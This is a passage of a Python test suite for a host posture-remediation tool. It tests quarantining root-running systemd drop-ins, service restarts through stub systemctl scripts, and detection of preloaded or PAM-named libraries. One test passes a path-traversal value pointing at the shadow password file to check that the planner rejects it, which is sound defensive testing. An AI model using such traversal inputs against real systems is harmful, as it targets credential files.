                      how="shadow")  # fmt: skip
    fix, _ = scripts("plan-sh2", "h1", [step], folder_root=str(tmp_path / "q"))
    ran = _run(fix, tmp_path, systemctl=SYSTEMCTL.replace("$STATE", str(state)))
    assert f"posture: 1 done {unit}" in ran.stdout and not unit.exists(), ran.stdout + ran.stderr
    assert "systemctl try-restart -- auditd.service" in (tmp_path / "tools.log").read_text()


def test_a_service_systemd_keeps_restarting_is_not_running_again(tmp_path):
    dropin, step, tools = _dropin(tmp_path)
    (tmp_path / "state" / "flaps").touch()  # Restart=always: active each time asked, but restarted meanwhile
    fix, _ = scripts("plan-fl", "h1", [step], folder_root=str(tmp_path / "q"))
    ran = _run(fix, tmp_path, **tools)
    assert "did not run again without it; put back" in ran.stdout and dropin.exists(), ran.stdout + ran.stderr


def _loaded_by(target: Path, **env: str) -> str:
    from src.posture.remediation.host_fix_script import COMMON

    body = COMMON.format(folder="/nonexistent") + f'\nloaded_by "{target}" "$(stat -c %d:%i -- "{target}")" -'
    ran = subprocess.run(["bash", "-c", body], capture_output=True, text=True, timeout=30,
                         env={"PATH": "/usr/bin:/bin", **env})  # fmt: skip
    return ran.stdout


def test_a_pam_module_or_a_preloaded_library_is_not_judged_by_who_has_it_loaded(tmp_path):
    named = "pam_unix.so"  # a module this host's PAM lines name: its PAM lines are judged instead (pam_unused)
    pam_text = "".join(p.read_text(errors="replace") for p in Path("/etc/pam.d").glob("*") if p.is_file()) \
        if Path("/etc/pam.d").is_dir() else ""  # fmt: skip
    (tmp_path / "pam").mkdir()
    module = tmp_path / "pam" / named
    preloaded = tmp_path / "libpre.so"  # every program maps it; its preload line is scrubbed with it
    vendor = tmp_path / "security" / "libvendor.so"  # a folder named security that is not PAM's: judged
    vendor.parent.mkdir()
    for lib in (module, preloaded, vendor):
        lib.write_bytes(b"\x7fELF" + b"\0" * 4096)
    preload = tmp_path / "ld.so.preload"
    preload.write_text(f"{preloaded}\n")
    cases = [(preloaded, False), (vendor, True)] + ([(module, False)] if named in pam_text else [])
    for lib, judged in cases:
        proc = _mapping(lib)
        try:
            out = _loaded_by(lib, PRELOAD=str(preload))
        finally:
            proc.kill()
            proc.wait()
            proc.stdout.close()
        assert (f"[{proc.pid}]" in out) is judged, (lib, out)


def test_the_fix_never_counts_its_own_parents(tmp_path):
    import sys

    from src.posture.remediation.host_fix_script import COMMON

    lib = tmp_path / "libparent.so"
    lib.write_bytes(b"\x7fELF" + b"\0" * 4096)
    body = COMMON.format(folder="/nonexistent") + f'\nloaded_by "{lib}" "$(stat -c %d:%i -- "{lib}")" -'
    # the program that has it mapped runs the check as its child, as posture's sudo runs the fix
    code = ("import mmap, subprocess, sys\nf = open(sys.argv[1], 'rb')\nm = mmap.mmap(f.fileno(), 0, prot=mmap.PROT_READ)\n"
            "r = subprocess.run(['bash', '-c', sys.argv[2]], capture_output=True, text=True, env={'PATH': '/usr/bin:/bin'})\n"
            "print(repr(r.stdout))\n")  # fmt: skip
    ran = subprocess.run([sys.executable, "-c", code, str(lib), body], capture_output=True, text=True, timeout=60)
    assert ran.stdout.strip() == "''", ran.stdout + ran.stderr


def test_a_common_word_library_name_is_not_named_by_every_file_that_says_the_word(tmp_path):
    from src.posture.remediation.host_fix_script import COMMON

    etc = tmp_path / "etc"
    etc.mkdir()
    (etc / "rsyslog.conf").write_text("$FileOwner root\n*.emerg :omusrmsg:root\n")
    (etc / "redis.conf").write_text("loadmodule /opt/mods/root.so\n")
    (etc / "php.ini").write_text("extension=bash\n")
    common = COMMON.format(folder=str(tmp_path / "q"))
    assert _named_in(common, etc, "/usr/lib/x/root.so").split() == [str(etc / "redis.conf")], "by its path"
    assert _named_in(common, etc, "/usr/lib/php/bash.so").split() == [str(etc / "php.ini")], "a loading line"
    assert _named_in(common, etc, "/usr/lib/x/omusrmsg.so").strip() == "", "a word on a line that loads nothing"
    (etc / "rsyslog.conf").write_text('module(load="imuxsock")\nmodule(load="imklog")\n')
    assert _named_in(common, etc, "/usr/lib/x86_64-linux-gnu/module.so").strip() == "", "a borrowed common word"
    assert _named_in(common, etc, "/usr/lib/x86_64-linux-gnu/rsyslog/imuxsock.so").split() == [
        str(etc / "rsyslog.conf")
    ]


def test_a_changed_by_path_from_the_host_cannot_leave_the_unit_folders():
    from src.posture.remediation import linux_fixes

    action, why = linux_fixes.action(_finding("triage.service_runs_as_root", name="/etc/systemd/system/../../shadow",
                                              version="redis-server.service", scanner="posture-triage-services"))  # fmt: skip
    assert action is None and why


def _function_lines(text: str, name: str) -> list[str]:
    start = text.index(f"{name}() {{")
    lines = []
    for line in text[start:].splitlines():
        lines.append(line.strip())
        if line.strip() == "}":
            return lines
    raise AssertionError(name)


def test_the_check_and_the_fix_judge_loaded_and_named_libraries_alike():
    from src.posture.remediation.host_fix_script import COMMON

    check = _check_script()
    fix = COMMON.format(folder="/x").replace("${PRELOAD:-/etc/ld.so.preload}", "/etc/ld.so.preload")
    for name in ("loaded_by", "named_in"):
        assert _function_lines(check, name) == _function_lines(fix, name), name


def test_named_in_finds_a_name_in_a_long_config_under_pipefail(tmp_path):
    from src.posture.remediation.host_fix_script import COMMON

    etc = tmp_path / "etc"
    (etc / "postgresql").mkdir(parents=True)
    filler = "".join(f"# setting {i}\nwork_mem_{i} = 4MB\n" for i in range(4000))  # well over 64 KiB
    (etc / "postgresql" / "postgresql.conf").write_text(filler + "shared_preload_libraries = 'pg_sysmon'\n")
    common = "set -uo pipefail\n" + COMMON.format(folder=str(tmp_path / "q"))
    assert "postgresql.conf" in _named_in(common, etc, "/usr/lib/postgresql/16/lib/pg_sysmon.so")


def _systemctl_lists(
    tmp_path: Path, frag: str, drop_ins: list[str], defaults: str = "yes", triggered: str = ""
) -> Path:
    """A systemctl that answers `show -p FragmentPath -p DropInPaths --value` as systemd does (two lines),
    and `show -p DefaultDependencies` / `-p TriggeredBy` (one line each)."""
    stub = tmp_path / "sysbin"
    stub.mkdir(parents=True)
    (stub / "systemctl").write_text(  # only the properties asked for, in order, as systemd prints them
        "#!/bin/sh\n"
        f'case "$*" in *"-p FragmentPath"*) printf "%s\\n" {frag!r} ;; esac\n'
        f'case "$*" in *"-p DropInPaths"*) printf "%s\\n" {" ".join(drop_ins)!r} ;; esac\n'
        f'case "$*" in *"-p DefaultDependencies"*) printf "%s\\n" {defaults!r} ;; esac\n'
        f'case "$*" in *"-p TriggeredBy"*) printf "%s\\n" {triggered!r} ;; esac\n'
    )
    (stub / "systemctl").chmod(0o755)
    return stub


def test_the_real_check_and_planner_agree_on_whether_systemd_applies_the_file(tmp_path):
    # end to end as make_host_fix_plan numbers the requests: the W answer comes under its own number
    folder = tmp_path / "redis-server.service.d"
    folder.mkdir()
    dropin = folder / "override.conf"
    dropin.write_text("[Service]\nUser=root\n")
    action = {"action": "quarantine", "path": str(dropin), "finding": "f1", "rule": "triage.service_runs_as_root",
              "service": "redis-server.service"}  # fmt: skip
    numbers = {request: n for n, request in enumerate(host_fix._requests(action), 1)}
    for listed, planned in (([str(dropin)], True), ([str(tmp_path / "other.service.d" / "override.conf")], False)):
        stub = _systemctl_lists(tmp_path / str(planned), "/usr/lib/systemd/system/redis-server.service", listed)
        ran = subprocess.run(["bash", "-c", _check_script(), "check"], input="".join(f"{r}\n" for r in numbers),
                             capture_output=True, text=True, timeout=60,
                             env={"PATH": f"{stub}:/usr/bin:/bin:/usr/sbin:/sbin", "LC_ALL": "C"})  # fmt: skip
        plan = host_fix._Plan(PLAN, _Host())
        host_fix._steps(plan, {"actions": [action], "manual": []}, ran.stdout, numbers)
        assert bool(plan.steps) is planned, (ran.stdout, plan.notes)
        if planned:
            assert plan.steps[0]["restart"] == "redis-server.service"


@pytest.mark.parametrize(("defaults", "triggered", "answer"), [
    ("yes", "", {"kind": "B", "boot": False, "socket": ""}),
    ("no", "", {"kind": "B", "boot": True, "socket": ""}),
    ("yes", "dbus.socket", {"kind": "B", "boot": False, "socket": "dbus.socket"}),
    ("yes", "a.socket b.socket", {"kind": "B", "boot": False, "socket": "a.socket"}),
    ("", "", {"kind": "B", "boot": True, "socket": ""}),  # systemd said nothing: never restarted
])  # fmt: skip
def test_the_check_answers_b_from_systemd(tmp_path, defaults, triggered, answer):
    stub = _systemctl_lists(tmp_path, "-", [], defaults, triggered)
    ran = subprocess.run(["bash", "-c", _check_script(), "check"], input="B\tdbus.service\nB\tbad name\n",
                         capture_output=True, text=True, timeout=60,
                         env={"PATH": f"{stub}:/usr/bin:/bin:/usr/sbin:/sbin", "LC_ALL": "C"})  # fmt: skip
    found = host_fix._answers(ran.stdout)
    assert found[1] == [answer] and found[2] == [{"kind": "X"}], ran.stdout


@pytest.mark.parametrize(("frag", "drop_ins", "asked", "applies"), [
    ("/usr/lib/systemd/system/redis-server.service", ["/etc/systemd/system/redis.service.d/a.conf"],
     "/etc/systemd/system/redis.service.d/a.conf", True),  # an alias's drop-in systemd lists
    ("/etc/systemd/system/redis-server.service", [], "/etc/systemd/system/redis-server.service", True),  # its fragment
    ("/usr/lib/systemd/system/redis-server.service", ["/etc/systemd/system/redis-server.service.d/override.conf"],
     "/etc/systemd/system/ssh.service.d/override.conf", False),  # same file name, another unit's
    ("/usr/lib/systemd/system/redis-server.service", ["/etc/systemd/system/redis-server.service.d/override.conf"],
     "/etc/systemd/system/redis-server.service.d", False),  # a folder, not a listed file
])  # fmt: skip
def test_the_check_answers_w_from_systemds_exact_list(tmp_path, frag, drop_ins, asked, applies):
    stub = _systemctl_lists(tmp_path, frag, drop_ins)
    ran = subprocess.run(["bash", "-c", _check_script(), "check"], input=f"W\tredis-server.service\t{asked}\n",
                         capture_output=True, text=True, timeout=60,
                         env={"PATH": f"{stub}:/usr/bin:/bin:/usr/sbin:/sbin", "LC_ALL": "C"})  # fmt: skip
    assert host_fix._answers(ran.stdout)[1] == [{"kind": "W", "applies": applies}], ran.stdout


PER_SERVICE = """#!/bin/sh
echo "systemctl $*" >> "$LOG"
for last; do :; done  # the unit: the last argument
case "$1" in
  is-active) case "$*" in *--quiet*) [ -e "$STATE/$last.active" ] && exit 0; exit 3 ;; esac
    [ -e "$STATE/$last.active" ] && { echo active; exit 0; }; echo inactive; exit 3 ;;
  try-restart) [ -e "$STATE/$last.fails" ] && rm -f "$STATE/$last.active"; exit 0 ;;
  show) case "$*" in *MainPID*) [ -e "$STATE/$last.root" ] && echo 1 || echo 4242 ;; *NRestarts*) echo 0 ;; esac ;;
esac
exit 0
"""


def _shared(tmp_path: Path, *flags: str):
    dropin, step, _ = _dropin(tmp_path)
    for name in ("a.service", "b.service"):
        (tmp_path / "state" / f"{name}.active").touch()
    for flag in flags:
        (tmp_path / "state" / flag).touch()
    tools = {"systemctl": PER_SERVICE.replace("$STATE", str(tmp_path / "state"))}
    fix, undo = scripts("plan-ab", "h1", [{**step, "restart": "a.service,b.service", "not_root": True}],
                        folder_root=str(tmp_path / "q"))  # fmt: skip
    return dropin, fix, undo, tools


def test_a_shared_drop_in_goes_back_when_the_second_service_does_not_run_again(tmp_path):
    dropin, fix, _, tools = _shared(tmp_path, "b.service.fails")
    ran = _run(fix, tmp_path, **tools)
    assert ": b.service did not run again without it; put back" in ran.stdout and dropin.exists(), ran.stdout


def test_a_shared_drop_in_says_which_service_still_runs_as_root(tmp_path):
    dropin, fix, _, tools = _shared(tmp_path, "b.service.root")
    ran = _run(fix, tmp_path, **tools)
    assert "but b.service still runs as root" in ran.stdout and "a.service still" not in ran.stdout, ran.stdout


def test_the_undo_of_a_shared_drop_in_restarts_each_service(tmp_path):
    dropin, fix, undo, tools = _shared(tmp_path)
    assert "posture: 1 done" in _run(fix, tmp_path, **tools).stdout
    (tmp_path / "tools.log").unlink()
    _run(undo, tmp_path, rooted=True, **tools)
    log = (tmp_path / "tools.log").read_text()
    assert dropin.exists() and "try-restart -- a.service" in log and "try-restart -- b.service" in log, log
